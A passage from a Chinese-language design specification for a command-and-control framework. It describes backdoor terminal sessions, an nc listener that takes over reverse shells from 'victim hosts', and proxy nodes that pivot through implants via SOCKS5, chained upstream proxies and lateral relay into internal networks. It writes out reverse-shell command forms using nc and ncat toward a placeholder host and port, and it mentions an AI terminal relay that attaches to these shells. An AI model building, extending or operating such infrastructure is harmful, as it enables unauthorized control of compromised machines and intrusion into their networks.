| | `CloseSession(SessionIdReq) → Ack` | 主动结束会话（编排失败时回收凭证） |

**凭证模型**：`CreateSession` 时按会话铸发两条独立凭证——后门侧会话密钥与
操作员侧 token，各不相同、各自**单次使用**。默认配对窗口 10 分钟
（`CreateSessionReq.ttl_seconds` 可覆盖，0 取节点默认）：两侧凭证须在窗口内各使用一次，
任一侧未接入则整个会话回收；**双侧配对成功后会话不再受 TTL 约束**，直到任一端断开
或 master 调 `CloseSession`。配对不要求固定顺序：浏览器先连或后门先连都能完成对接。
节点自身的接入密钥（`access_key`，master 调用凭据）**绝不出现在任何下发给被控端的内容里**。

后门侧密钥由节点按会话铸发，恒为 **32 个十六进制字符**（解码后 16 字节，作为本会话
的帧密钥）。**只有这一种形式**——部署级通讯密钥已取消，`CreateSessionReq` 原先的
`data_key_mode` 字段（字段号 5）随之退役并保留号不用。master 在编排前校验目标主机
`caps` 与节点 `features` 都含 `dp_key_v1`，不匹配即 fail-closed 拦截（不建立会话、
不下发 0xB3）并提示需重新编译并部署载荷。

连接形状：`ws://<终端节点地址><随机路由>?type=t|c&key=<对应凭证>`
（`type=t` 后门侧 / `type=c` 浏览器侧）。凭证本身即秘密，节点按凭证反查会话。

**连接健壮性**：节点每 25 秒发 WebSocket ping，60 秒内未收到 pong 即判定对端失联
并结束会话（半开连接检测）；单次写超时 10 秒；单帧上限 1 MiB。任一端断开都会立即
结束会话并回收两侧凭证，会话结束落审计日志（`system_log`）。

**帧类型**：浏览器侧输入用文本帧（键盘输入），输出用**二进制帧**——终端输出可能
包含任意字节（例如 `cat` 一个 ELF），文本帧会触发浏览器的 UTF-8 校验并以 1007
关闭连接；二进制帧保持字节透明，前端按 `Uint8Array` 交给 xterm 渲染（与 SSH 一致）。

**空明文与「终端输入」**：浏览器侧输入**一律**作为终端输入转发给后端，节点
不在这条通道上做魔术字符串匹配（输入或粘贴 `exit` 只是普通终端输入，不结束会话）。
浏览器的**空文本帧不转发**——空明文加密后是一段合法密文，后端无法据密文区分
「空输入」与「解密失败」。节点与后端判定解密失败时都用**带成功标志**的解密接口：
解密失败结束会话（不得把字节当作终端输入投递），合法空明文按空输出处理，
不结束会话也不杀进程。

**密文格式**：后门侧帧是 AES 密文，格式按 §6.3 的能力通告协商——后门侧在握手
请求上带 `X-VB-Cipher: 2` 时节点回帧用随机 IV 新格式，否则用旧格式；
节点能解开两种上行格式。浏览器侧不走密文（节点解密后以二进制帧转发明文）。

**窗口尺寸（resize）**：浏览器面板尺寸变化时发二进制控制帧
`{"t":"resize","c":<cols>,"r":<rows>}`；pty_worker 把最新尺寸转成 WebSocket
Ping 载荷 `vbpty1:resize:<cols>:<rows>` 下发给后门。后门接入时先以 Ping 载荷
`vbpty1:hello:resize` 声明能力，pty_worker 在收到声明前缓存尺寸、收到后补发；
未声明的后门不会收到 resize 控制。控制走 Ping/Pong 控制帧而不是数据帧，
旧版 pty_worker/后门会按 RFC 自动回 Pong 且不会把控制串写进 shell，因此新旧版本可并存。

**master 侧的编排顺序**（`POST /api/v1/c2/pty`）：

```
① 解析目标终端节点（台账 kind=pty），校验它是终端节点
② master → pty_worker.CreateSession  →  {ws_addr, beacon_key, operator_token}
③ master → 主机归属的 http_bind_worker.SendCommand(0xB3)
   content = "<ws_addr>|<beacon_key>|<可执行路径>"
④ master → 浏览器 {ws_addr, session_id, operator_token}
   浏览器凭 operator_token 直连 pty_worker 的终端端点
```

③失败时 master 调 `CloseSession` 回收已铸发的凭证，并返回可读错误（不下发任务）。
目标节点不可达、主机离线或归属解析失败时同样只返回可读错误。

### 5.4 NcWorkerService（nc_worker 实现，master 调用）——nc 监听器节点规范

承载**裸 nc 反弹 shell 接管**：worker 在部署配置的多个裸 TCP 端口上 accept 连接，
把每次连接登记为一条主机记录；操作员浏览器凭一次性凭证直连本节点的 WebSocket
终端端点，字节流**不经 master**，也不经本 RPC 面。

| 分组 | 方法 | 说明 |
|---|---|---|
| 状态 | `GetStatus(Empty) → WorkerStatus` | 探活与状态；meta_json 带终端端点地址、随机路由与 `shell_ports` |
| 主机 | `ListHosts(ListNcHostsReq) → ListNcHostsRsp` | 在线 + 离线历史（`alive_only` 可只取在线） |
| | `SetHostRemark(NcHostRemarkReq) → Ack` | 修改/清空主机备注 |
| | `CloseHost(NcHostIdReq) → Ack` | 下线：关闭裸 TCP 并置离线 |
| | `RemoveHost(NcHostIdReq) → Ack` | 删除离线记录；在线记录返回失败 |
| 终端 | `CreateOperatorSession(CreateNcSessionReq) → CreateNcSessionRsp` | 铸发一次性操作员凭证并预占主机 |
| | `ReleaseOperatorSession(ReleaseNcSessionReq) → Ack` | 按凭证释放**尚未挂载**的待接入预占 |
| 接入 | `CreateAccessCredential(CreateNcCredentialReq) → CreateNcCredentialRsp` | **可选**：铸发一次性反弹接入凭据 |

**配置**：`nc_worker.json` 的 `shell_bind`（默认 `0.0.0.0`）与 `shell_ports`
（整数数组，默认 `[4444]`）决定裸 TCP 监听；`listen`（默认 `:27005`）是操作员
HTTP/WS 数据面，`rpc_listen`（默认 `:7940`）是 gRPC。端口重复、越界或与
操作员/gRPC 端口冲突时进程拒绝启动。

**主机记录**：每条记录对应一次 TCP 连接，包含连接级 UUID、反弹 IP/源端口、
监听端口、上线时间、下线时间、在线状态与备注，持久化在 `nc_worker.db` 的
`nc_host` 表。连接断开只置离线并保留历史；同一 IP 重连创建新记录（不按 IP 合并）。
进程重启时把遗留 `alive=1` 的记录全部置离线，避免虚假在线。输出滚动缓存、
终端占用与凭证都是内存态。

**离线历史保留上限**：反弹端口是对外暴露的，任何能连上的人都能制造记录——离线
历史因此有上限（内置常量，缺省 2000 条）：超出时节点淘汰**最早上线且已离线**的
记录，在线记录不受影响。裸 nc 通道本身没有加密与主机标识。

**接入鉴权（`CreateAccessCredential`）**：反弹连接 MUST 先携带**接入凭据**完成
认证，凭据认证通过后节点才登记主机记录。凭据由 **nc_worker 自行铸发**：

- `CreateAccessCredential{listen_port, subject, ttl_seconds}` →
  `{ok, message, credential, expires}`；`listen_port` 必须是本节点已配置的反弹端口。
- 凭据是 32 位十六进制（128 位随机），**单次使用**、有效期上限 10 分钟、绑定到
  具体反弹端口。
- 凭据只存在于**节点进程内存**：不落库、不进系统日志、不出现在主机记录或任何
  列表响应里；它唯一的出口是铸发时的这一次响应。
- 受害端在反弹命令里把凭据作为**首行**发出（`XVB1 <token>\n`）。节点读首行
  （≤128 字节、8 秒超时）校验后**剥离**该行——凭据因此不会进入操作员终端的
  回显缓冲，也不会进节点日志。
- 校验失败、超时或首行不是凭据行：节点关闭连接，**不写主机记录、不建会话**。
- 端口不匹配时**不消费**凭据（该凭据在自己的端口上仍有效）。
- 反弹命令形态：Linux `printf 'XVB1 <token>\n'; nc <host> <port>`；
  Windows `cmd /c "echo XVB1 <token>| ncat <host> <port>"`。
- 凭据在 0xA1 命令串里内嵌，落库与展示时按 `XVB1 <token>` 形态掩码
  （`pkg/taskredact`）。

**降级规则**：`CreateAccessCredential` 是**可选方法**，旧 nc_worker 未实现时回
`UNIMPLEMENTED`。master 据此明确提示「该节点未升级、不支持接入鉴权」，按
「可选能力探测不污染节点离线原因」处理——不写台账离线原因、不改变节点在线状态。
`nc/v1` 标识不变。

**准入三道闸**：反弹端口对公网开放，除接入鉴权外节点另有来源 IP 限流
（令牌桶，容量 100、每秒补 60）与在线槽位封顶（2000）、并发认证数封顶（256）——
扫描器用连接洪水顶不掉真实受害主机的槽位。

**凭证与占用**：`CreateOperatorSession` 铸发 32 位操作员 token（单次使用，
默认 TTL 60 秒，clamp 10 秒–10 分钟），并在铸发时**原子预占**目标主机；
同一主机已有操作员或待接入凭证时返回可读失败。WebSocket 升级失败归还凭证允许
重试；挂载成功转为已挂载；操作员断开、主机下线或凭证过期释放占用。节点自身的
`access_key` 只在 master 调用的 metadata 中出现，绝不下发给浏览器。

**显式释放（`ReleaseOperatorSession`）**：待接入预占也可以由**凭证持有者**主动
释放，入参是 `host_id` + `operator_token`：

- **只认凭证本身**：凭证与主机不匹配即拒绝——否则任何一次调用都能踢掉别的操作员
  的预占，单占用语义会退化成「先到先得但可被抢」。
- **只释放尚未挂载的预占**：终端已挂载（凭证已被消费）或正在接入时拒绝释放，
  挂载后的占用随连接断开释放，不经本路径。
- **幂等**：凭证未知、已过期、已释放或已被消费时返回可读失败，且不改变任何占用
  状态；重复释放的第二次同样是可读失败。
- 释放成功写节点系统日志留痕，日志**只记主机标识与结果，不含凭证本体**。

master 侧用途：AI 终端中转（`nc.relay.open`）挂载失败时，master 根本没连上节点
的数据面，节点无从得知这次申请已作废，预占本会干等到凭证 TTL 到期。master 随即
调本方法释放，占用即刻解除，人工操作员不必等。

**降级规则**：本方法是非破坏性演进，旧 nc_worker 未实现时回 `UNIMPLEMENTED`。
master 按「可选能力探测不污染节点离线原因」处理——不写台账离线原因、不改变节点在线
状态，只在失败原因里说明占用保留到节点侧凭证有效期结束。`nc/v1` 标识不变，
旧节点免升级、免重新探活。

连接形状：`ws://<nc节点地址><随机路由>?type=c&key=<operator_token>`。
文本帧是操作员输入，二进制帧是原始输出；**没有 resize 控制帧**（nc 没有 PTY），
worker **不解释**魔术字符串 `exit`。关闭 WebSocket 只 detach，不关闭反弹 shell；
要终止 shell 必须显式调 `CloseHost`。读循环始终 drain 裸 TCP，输出进入有界
ring buffer（默认 64 KiB）供挂载回放；某操作员发送队列拥塞时断开该操作员，
不阻塞反弹端。节点每 25 秒发 ping、60 秒无 pong 判定失联，单帧上限 1 MiB。

**master 侧编排**（`POST /api/v1/c2/nc/session`）：

```
① 校验控制台会话与目标节点 kind=nc
② master → nc_worker.CreateOperatorSession → {ws_addr, operator_token, expires}
③ master → 浏览器 {host_id, ws_addr, operator_token, expires}
   浏览器凭 operator_token 直连 nc_worker 的终端端点
```

主机列表/备注/下线/删除分别走 `POST /api/v1/c2/nc/{hosts,setremark,close,remove}`。
这些操作写入 master 执行日志（`nc_open` / `nc_remark` / `nc_close` / `nc_remove`），
日志与响应 MUST NOT 包含操作员凭证、终端 ws 地址或节点接入密钥。

裸 nc 通道本身没有加密与主机标识；worker 只如实登记**通过接入认证**的连接，
不提供来源白名单与自动保留策略。

**master 侧编排**（`POST /api/v1/c2/nc/credential`，要 `host:op`）：

```
① 校验控制台会话与目标节点 kind=nc
② master → nc_worker.CreateAccessCredential{listen_port} → {credential, expires}
③ master → 浏览器 {worker, listen_port, host, credential, expires, command}
   浏览器把 command 作为 0xA1 任务下发给受害主机（或复制到受害端执行）
```

master 只转发调用与结果，**不持有凭据的生成材料、不落库凭据**。执行日志记
`nc_credential` 动作，只含节点与端口，**不含凭据本体**。

### 5.5 ProxyWorkerService（proxy_worker 实现，master 调用）——代理节点规范

承载**端口转发代理**：代理节点统一管理多条转发，每条绑定一个 TCP 监听端口；后门凭
0xB5 的 16 位转发 key 出站连接控制 WebSocket，外部客户端接入监听端口时，节点经控制
隧道通知后门建立数据 WebSocket，转发字节流**不经 master**。

转发由三个正交维度组成（`CreateForwardReq` 字段 12–15、`ForwardMsg` 字段 21–26）：

| 维度 | 取值 | 语义 |
|---|---|---|
| `mode` | `port`（缺省）/ `socks5` | 目标模式：固定目标 / RFC 1928 动态目标（每个 CONNECT 由控制帧下发目标） |
| `exit_mode` | `beacon`（缺省）/ `worker` / `upstream` | 出口：后门拨号 / 代理节点本机拨号 / 经上游代理节点的 SOCKS5 出口 |
| `relay_transport` | `direct`（缺省）/ `lateral` | 0xB5 数据面传输：后门直拨代理节点 / 经横向链路 `OPEN(connect)` 中转（仅内网叶子） |

约束（master 与 proxy_worker **双侧**校验，任一不满足即 `ok=false` + 可读原因，MUST NOT
用 gRPC 错误码）：

- `mode=socks5` 且 `exit_mode=beacon` 时任务目标段写 `-`（后门不使用固定目标）；动态目标
  由 `open` 控制帧逐连接下发，后门 MUST 具备 caps `proxy_socks_v1`（master 前置拦截）。
  `mode=socks5` 的出口可以是 `beacon` / `worker` / `upstream` 三者之一（见下方 SOCKS5
  监听口）。
- `exit_mode=worker`：不要求 `host_id` / `listener_worker`，转发完全由代理节点本机拨号。
- `exit_mode=upstream`：不要求主机；节点为每条外部连接（或每个 SOCKS5 CONNECT）建立到
  上游互联通道的 SOCKS5 客户端，`CONNECT` 目标为转发目标（`mode=port`）或客户端 SOCKS5
  请求的目标（`mode=socks5`），并把上游应答按协议回给本地客户端。
- `relay_transport=lateral`：只允许与 `exit_mode=beacon` 组合（`worker` / `upstream`
  时忽略该字段——数据面不经后门）；MUST 同时满足主机是内网叶子
  （`lateral.parent_host_id` 非空）且主机 caps 含 `proxy_relay_v1`；控制与每条数据
  WebSocket 都经横向链路 `OPEN(connect)` 的字节流承载，不再直拨代理节点。master 在
  `exit_mode=beacon` 且主机是内网叶子、调用方未显式指定传输时**自动置位**
  `lateral`；主机不是内网叶子却显式要求 `lateral` 时拒绝创建（不静默改直连）。
- `mode=port` + `exit_mode=beacon` + `relay_transport=direct` 的行为与存量完全一致。
- 代理节点 MUST 在 `meta_json.features` 声明 `proxy_stream_key_v1`（必需特征）；
  `socks5_v1` / `upstream_v1` / `port_probe_v1` 是可选能力特征，未声明即对应入口对
  master 降级（fail-closed）。主机 caps 门控失败时提示重新编译后门，master MUST NOT
  下发给旧后门承载不了的 0xB5。

| 分组 | 方法 | 说明 |
|---|---|---|
| 状态 | `GetStatus(Empty) → WorkerStatus` | 探活与状态；meta_json 带数据面地址、隧道路由、转发绑定地址、对外主机、端口区间与 `features` |
| 转发 | `CreateForward(CreateForwardReq) → CreateForwardRsp` | 幂等创建：按模式矩阵绑定端口、铸发 16 位 key 与外部客户端凭据；`forward_id` 由 master 生成 |
| | `CloseForward(ForwardIdReq) → Ack` | 关监听器、控制 WS 4001、全部 stream；记录保留 |
| | `RemoveForward(ForwardIdReq) → Ack` | 关停并删除记录（允许 active，供回滚/清理） |
| | `ListForwards(ListForwardsReq) → ListForwardsRsp` | 转发列表；**不含 access key、控制 ws 地址与 client_key** |
| | `SetForwardRemark(SetForwardRemarkReq) → Ack` | 修改/清空备注 |
| | `GetForwardTask(ForwardIdReq) → ForwardTaskRsp` | 重新下发：仅 active、`exit_mode=beacon` 且控制隧道未连接时返回任务内容 |
| | `GetClientKey(ForwardIdReq) → ClientKeyRsp` | **可选**：取回外部客户端凭据 |
| 端口探测 | `ProbePort(ProbePortReq) → ProbePortRsp` | **可选**：`port=0` 推荐空闲端口；`port>0` 检查占用/越界 |
| 目标探测 | `ProbeForwardTarget(ProbeForwardReq) → ProbeForwardRsp` | **可选**：经一条转发探测目标（SOCKS5 动态目标 / 固定目标转发自身目标；TOP 编排与控制台「测试连通」） |
| 互联通道 | `CreateUpstreamLink(CreateUpstreamLinkReq) → UpstreamLinkRsp` | **可选**：创建到上游代理节点 SOCKS5 出口的互联通道 |
| | `ListUpstreamLinks(Empty) → ListUpstreamLinksRsp` | **可选**：列举互联通道（不含凭据） |
| | `RemoveUpstreamLink(UpstreamLinkIdReq) → Ack` | **可选**：删除互联通道 |

**配置与持久化**：`proxy_worker.json` + `key.txt`。`listen`（默认 `:27006`）是控制/数据
WebSocket 数据面，`route_path` 是随机端点路径；`rpc_listen`（默认 `:7950`）是 gRPC；
`forward_bind`（默认 `0.0.0.0`）是转发监听绑定地址（也是端口探测的试绑地址）；
`forward_public_host` 是外部访问转发端口时展示/使用的主机；`port_min`/`port_max` 限定
可创建的监听端口区间，**缺省 20000–60000**（配置显式给出时沿用，如编排模板的
30000–30099，部署时需与防火墙放行区间对齐）。转发持久化在 `proxy_worker.db` 的
`proxy_forward` 表（additive 列 `mode` / `exit_mode` / `upstream_link_id` /
`relay_transport`，迁移缺省 `port` / `beacon` / 空 / `direct`），互联通道在
`proxy_upstream` 表；进程重启后按记录重新绑定 active 转发，单条绑定失败置
`bind_error` 并 30 秒退避重试。

**端口探测（可选方法 `ProbePort`）**：

- `port=0`：从节点内单调游标开始遍历 `port_min..port_max`（游标回绕），跳过已被 active
  转发占用的端口、节点自身端口（gRPC / 数据面）与试绑失败的端口，返回第一个可绑定端口；
  应答 `port` 为推荐值、`available` 恒为 `true`。
- `port>0`：检查该端口是否可用；越界、节点保留端口、已有转发占用、试绑失败均回
  `available=false` + `reason`（业务成功，可用性由 `available` 表达）。
- **探测即试绑**：在 `forward_bind` 上 `net.Listen` 成功后立即关闭，MUST NOT 为检查而
  长期占用端口。探测与创建之间存在竞态，创建时仍以真实绑定结果为准（失败回
  `bind_error` 可读原因），探测结果只是提前提示。
- 应答带 `port_min` / `port_max` 与当前占用的 `taken_ports`，前端据此提示区间与不可选端口；
  端口输入框失焦即校验、提交前再校验一次。
- 未实现本方法的旧节点回 `UNIMPLEMENTED`，master 降级为操作员手填端口（创建仍校验区间）。

**目标探测（可选方法 `ProbeForwardTarget`）**：探测一条 **active** 转发的目标可达性并测往返时延。
`mode=socks5`：以 SOCKS5 客户端身份连本机监听口（用户名=转发 ID、口令=客户端凭据），CONNECT 到
请求的 `target`（必须是 `host:port`）。`mode=port`：`target` 必须是该转发自己的固定目标，节点为
自身回连地址签发一张票据、连本机监听口，以数据通道配对成功为可达（`exit_mode=beacon`），或以
代理节点 / 上游拨号成功为可达（`exit_mode=worker` / `upstream`）；探测不改变转发记录与状态，自签
票据只被探测连接消费。失败（转发不存在/已关闭/端口异常/无客户端凭据/目标不可达/目标与转发记录
不一致）回 `ok=false` + 可读原因；成功回 `rtt_ms`。`timeout_ms<=0` 取节点缺省 10 秒、下限 1 秒。
输入非法用 `ok=false`，MUST NOT 用 gRPC 错误码。

**SOCKS5 监听口（`mode=socks5`）**：

- 认证：支持 RFC 1929 用户名/口令——`username = 转发 ID`、`password = 该转发的外部客户端
  凭据（client_key）`；也接受「无认证」（方法 `0x00`），但**仅当**来源 IP 已通过既有
  `/<route_path>/auth` 换票接口持有有效票据（与固定转发同一套票据机制）。两种方式任一
  通过即放行，都不过 → 方法选择回 `0xFF` 并关闭。
- 命令：仅 `CONNECT`（0x01）；`BIND` / `UDP ASSOCIATE` 回 `0x07 Command not supported`。
  地址类型支持 IPv4（0x01）/ 域名（0x03，长度 1–255）/ IPv6（0x04）。
- CONNECT 流程（`exit_mode=beacon`）：登记 pending（含目标串）→ 控制帧
  `open|<token>|<stream_key>|<target>` → 等待数据 WS 配对成功（≤10s）→ 回 SOCKS5 成功
  应答（`VER=5,REP=0,RSV=0,ATYP=1,BND.ADDR=0.0.0.0,BND.PORT=0`）→ 双向转发。后门
  `error|<token>|<reason>` 或配对超时 → 回 `REP=0x05`（Connection refused）/
  `REP=0x06`（TTL expired）并关闭。
- CONNECT 流程（`exit_mode=worker`）：节点本机 `net.Dial` 目标（≤10s），成功即回成功
  应答，失败回 `REP=0x05`。
- CONNECT 流程（`exit_mode=upstream`）：节点向上游 SOCKS5 发 CONNECT（带上游凭据），把
  上游应答的 `REP` 原样回给客户端后转发字节流。
- **固定转发（`mode=port`）的监听口保持裸 TCP 透明 + 源 IP 票据，不识别 SOCKS5**——
  避免误伤 HTTP / SSH / mstsc 等任意 TCP 协议。

**控制隧道与数据面协议**（转发字节流不经 master）：

- 后门出站连接 `<public_addr><route_path>?type=t&key=<16位转发key>`（鉴权失败 HTTP 401、
  监听器未就绪 HTTP 503）；首帧 `hello|proxyv1`，节点回
  `ready|<forward_id>|<listen_port>`（末尾可 additive 携带节点密文格式版本；旧节点无此段）。
  节点随后每接受一个外部客户端连接就发一条控制帧，并等待后门建立数据 WS。
- 控制帧 `open`：
  - 固定目标：`open|<stream_token>|<stream_key>`；协商 AAD 加密 v3 时追加第 4 段
    `<cipherVer>`（见 §6.3）。
  - SOCKS5：`open|<stream_token>|<stream_key>|<target>`——`target` 恒为第 4 段（后门据此
    动态拨号，为空时回落 0xB5 第 3 段的固定目标）；协商 v3 时第 5 段追加 `<cipherVer>`。
  - 后门拨号失败回 `error|<stream_token>|<reason>`；节点把原因写入 `last_error`（只更新
    错误、不改状态）并关闭外部连接。
- 数据 WebSocket：后门连 `?type=d&key=<转发key>&stream=<stream_token>`。`stream_token`
  32 位、单次使用、10 秒 TTL、绑定控制连接代次；`stream_key` 是节点为本 stream 铸发的
  **一次性帧密钥**（32 个十六进制字符，解码后 16 字节）。
- 数据帧：AES-128-CBC-PKCS7 的 hex 文本帧（旧格式，密钥即 `stream_key`，不派生、不依赖
  部署级共享密钥）；协商 v3 后改用 AES-128-GCM，AAD 为 `vb3|<方向>|<stream_token>`。
  `vbfwd1:fin` 哨兵传播 TCP 半关闭；单条数据 WS 消息上限 1 MiB，后门按 32 KiB 分片发送。
- 关闭码：4001=手动关闭、4002=被新连接取代、4003=协议错误、1001=节点停机；后门控制断开
  后保持监听并 5 秒重试同一 key，遇到 4001/4002/4003 或握手 401 永久退出。

**互联通道（代理节点 ↔ 代理节点，可选方法）**：上游代理节点 B 上先有一条
`mode=socks5`、`exit_mode=worker` 的转发（目标段 `-`、端口由 B 探测后创建），下游代理
节点 A 保存到它的 SOCKS5 公网地址与凭据：

- `CreateUpstreamLink`：请求 `{link_id, name, peer_addr, peer_forward_id, username,
  password, created_by, remark}`；`link_id` 由 master 生成并作为**幂等键**，`peer_addr`
  是 B 的 SOCKS5 出口 `host:port`，`username = peer_forward_id`、`password = B 的
  client_key`。A MUST 用节点本地 `keys.local_key` 加密 `password` 落库（`proxy_upstream`
  表），MUST NOT 回显；创建后 MUST 以 `peer_addr` 为目标做一次 SOCKS5 握手 + CONNECT
  验证，失败返回 `ok=false`（master 据此回滚：删除 B 上转发与 A 上记录）。
- `ListUpstreamLinks`：返回元数据与状态（`status` `active`/`error`、`last_error`、
  `last_ok_at`、`created_at`、`created_by`、`remark`、累计流量与当前连接数）；
  **username（= peer_forward_id）可展示，password 永不回显**。
- `RemoveUpstreamLink`：删除记录并关闭该通道上的全部连接；记录不存在时幂等成功；
  **仍被 active 转发引用时拒绝删除**（先关闭/删除那些转发）。
- 数据面：`exit_mode=upstream` 的每次外部连接（或每个 SOCKS5 CONNECT）由 A 建立到
  `peer_addr` 的 SOCKS5 客户端，完成认证后 `CONNECT` 目标，把上游应答原样回报给本地
  客户端；多级接力 = 上游转发本身也配置 `exit_mode=upstream`（B→C），逐级透传。
- 健康状态：最近一次成功/失败时间与 `last_error` 展示；凭据不出现在任何应答、日志与
  审计里。

**0xB5 六段内容与重新下发**：master 在创建转发或重新下发时拼装：

```
<代理节点控制ws地址>|<16位转发key>|<目标地址或 ->|<转发ID>|<mode:port|socks5>|<transport:direct|lateral>
```

- master 拼装时**统一写满六段**（`mode=port` + `transport=direct` 也显式写出），不再产生
  新的四段内容；四段格式只用于兼容：旧 worker 的 `GetForwardTask` 可能只返回四段，
  master 原样下发（旧后门按四段语义执行）。新 worker 场景下 master 用节点返回内容的
  前两段（控制 ws 地址与转发 key）+ 列表中的目标/模式/传输重新拼装六段后下发。
- 旧后门用 `SplitN(content,"|",4)` 解析：六段内容下第 4 段是 `转发ID|mode|transport`，
  只影响其进程内去重/日志键、不影响行为；`socks5` / `lateral` 仍由 caps 门控，旧后门
  不会被要求承载。
- `GetForwardTask` 只对 **active、`exit_mode=beacon` 且控制隧道未连接** 的转发返回内容；
  `exit_mode=worker/upstream` 的转发不依赖后门，重新下发直接返回「无需重新下发」的
  可读提示；已关闭/已连接/不存在时返回 `ok=false` 可读原因。
- `content` 是敏感内容：MUST NOT 写入日志、审计、列表或浏览器响应；master 只把它放进
  0xB5 任务。
- 重发（redispatch）语义：重新下发同一 `forward_id` 的任务内容，MUST NOT 改变
  `access_key` / 监听端口 / 模式；旧后门收到六段时按 `SplitN(...,4)` 解析，第五、六段落在
  第 4 段内只影响其进程内去重键、不影响行为（master 对缺新 caps 的旧后门也不会下发
  socks5 / lateral）。

**横向中继接入（`relay_transport=lateral`）**：内网叶子后门不出网，改为用横向链路把代理
协议跑在监听器中转的字节流上：

- 后门对**控制 WS 与每条数据 WS** 各开一条 `OPEN(connect, <代理节点 public_addr 的
  host:port>)` 流，把 WebSocket 握手与数据跑在该字节流上（gorilla `Dialer.NetDial`）。
  流打开失败视为该隧道不可用，按既有重连策略处理（经链路重连间隔 5 秒、永久错误退出）。
  只有编译期带横向链路配置的内网叶子后门才能承载该传输（直连后门回报「不支持该功能」），
  且控制地址只能是 `ws://`（链路已提供端到端 AEAD，链路内无 TLS 终止点；`wss://`
  回报不支持）。目标拨号上限 8 秒（为 stream TTL 留余量）。
- 监听器只有 `lateral.relay.enabled=true` 且目标命中 `lateral.relay.allow` 白名单
  （`CIDR` / `CIDR:port` / `host:port` / `host:portStart-portEnd` / `*:port`）才拨号；
  同时执行 `max_streams` 与 `max_bytes_per_stream` 上限：并发超限回 `OPEN_ERR`，单流
  字节超限关闭该 stream（均写节点审计）。目标必须是任务内容给出的确切 `host:port`，
  不提供任意 CONNECT / SOCKS / UDP。
- 多级：父级自身也是内网叶子时，监听器 `GetLateralTask` 返回 0xB6 的 `stream` 形式
  （见 §10），父级用自己上行链路的 `OPEN(relay, <子 link_id>)` 作中继通道，监听器在该
  link 上接受 relay 流并为下级建立子链路会话——代理隧道因此可经
  「叶子 → 父级叶子 → 监听器 → 代理节点」多级字节搬运。
- 失败语义：中继不可达 / 白名单拒绝时后门回报可读原因（隧道不可用、按重连策略），
  master MUST NOT 静默改回直连。

**外部客户端接入鉴权**：转发监听端口对公网开放，接入鉴权由两把凭据承担：

- **客户端凭据**（`client_key`）：128 位随机（32 个十六进制字符），由 **proxy_worker
  自行铸发**，与后端侧的 16 位 `access_key` **完全分离**（两者面向的受众与暴露面不同，
  混用会让「后端 key 泄露」与「客户端 key 泄露」互相牵连）。它加密落库（节点本地
  `keys.local_key`），只在创建应答与 `GetClientKey` 应答里出现；转发列表与任何其它
  接口都不返回。
- **票据**：客户端凭 `X-VB-Fwd-Key` 请求头换一张绑定**来源 IP** 的短期票据
  （TTL 60 秒、单次使用、内存态）。端点是 `<route_path>/auth?forward_id=<id>`，
  凭据错误与转发不存在返回同一个 401（不区分二者）。SOCKS5 监听口也接受「先换票、
  再以无认证方法接入」，两种认证方式共用同一张票据表。
- **校验必须在发送 `open` 之前**：未授权的连接若能走到发 `open`，后端就会为它拨一次
  目标——未经认证的连接洪水能让受害主机持续对内网目标发起拨号（资源耗尽 + 借受害主机
  做间接端口扫描）。校验在前，攻击流量根本到不了后端。
- 存量转发（升级前创建、没有客户端凭据）按未授权处理，**不回落到无鉴权**；
  `GetClientKey` 对它返回可读失败，提示重新创建转发。

**降级规则**：`GetClientKey`、`ProbePort`、`ProbeForwardTarget`、`CreateUpstreamLink`、
`ListUpstreamLinks`、`RemoveUpstreamLink` 都是**可选方法**，旧 proxy_worker 未实现时回
`UNIMPLEMENTED`。master 据此明确提示「该节点未升级、不支持该能力」，按「可选能力探测
不污染节点离线原因」处理——不写台账离线原因、不改变节点在线状态。`proxy/v1` 标识不变；
能力差异由 `meta_json.features`（`socks5_v1` / `upstream_v1` / `port_probe_v1`）与
`capability_json` 承载，master 对缺少对应特征的节点隐藏相关入口（fail-closed）。

**master 侧编排**：

```
① 校验代理节点 kind=proxy 且在线；按模式矩阵做能力门控：
   mode=socks5        → 主机 caps 含 proxy_socks_v1
   relay_transport=lateral → 主机是内网叶子且 caps 含 proxy_relay_v1
   节点 features 含 proxy_stream_key_v1（必需）与所用可选能力特征
② forward_id = UUID；端口可由 ProbePort 推荐（未升级则操作员手填）
③ 若 exit_mode=upstream：先确保互联通道（CreateUpstreamLink；上游转发由 master
   在 B 上以 mode=socks5、exit_mode=worker 创建并取回 public_addr/forward_id/client_key）
④ master → proxy_worker.CreateForward →
   {control_ws_addr, access_key, public_addr, client_key, mode, exit_mode}
⑤ master → 主机所属 http_bind_worker.SendCommand(0xB5,
       control_ws_addr|access_key|target|forward_id|mode|relay_transport)
⑥ 失败时 master → proxy_worker.RemoveForward(forward_id) 回收；互联通道按回滚流程清理
⑦ 返回浏览器 {forward_id, listen_port, public_addr, target, mode, exit_mode,
   status, client_key, client_key_hint}
```

转发列表走 `POST /api/v1/c2/proxy/list`（`proxy:view`）；关闭/备注走
`/proxy/{close,setremark}`（`proxy:op`）；创建/删除/重新下发与取回外部客户端凭据走
`/proxy/{create,remove,redispatch,clientkey}`（`proxy:danger`）。端口探测走
`/proxy/port/{recommend,check}`（`proxy:view`）；互联通道走
`/proxy/link/{list,create,remove}`（list=`proxy:view`，create/remove=`proxy:danger`）；
代理 TOP 的 `top/graph`、`top/status` 是 `proxy:view`，`top/plan/save` 是 `proxy:op`，
`top/run`、`top/abort`、`top/restore` 是 `proxy:danger`（TOP 图与编排模型见代理管理页
说明）。

这些操作写入 master 执行日志（`proxy_forward_create` / `proxy_forward_close` /
`proxy_forward_remove` / `proxy_forward_remark` / `proxy_forward_redispatch` /
`proxy_client_key`，新增 `proxy_link_create` / `proxy_link_remove` / `proxy_top_save` /
`proxy_top_run` / `proxy_top_abort` / `proxy_top_restore`）。日志与响应 MUST NOT 包含
16 位转发 key、外部客户端凭据、上游通道 password、控制 ws 地址或节点接入密钥；审计只记
节点/主机/端口/目标/链路 id。

## 6. 数据面协议（RPC 编排的下游，不是 RPC 面）

> 本章描述**字节流**协议：被控端、浏览器、外部客户端与 worker 之间的 HTTP / WebSocket /
> 裸 TCP 通道。它们**不是 gRPC 面**，不经过 master，鉴权靠 RPC 铸发的一次性凭据。
> 读本章前先确认：master 的职责到「铸发凭据 + 把地址与凭据写进任务内容」为止。

### 6.1 文件直传协议（凭据握手 + 统一帧）

目标：被控端收发文件的字节流**不经 master 中转**。

```
① 操作员经 master 代理上传文件到 fileworker 的 file 桶（持久存储分区，
   对象 key = filetime）或 temp 桶（中转分区，取完即删）
② master 调 FileWorkerService.GrantTransfer（PULL/PUSH，附 bucket）
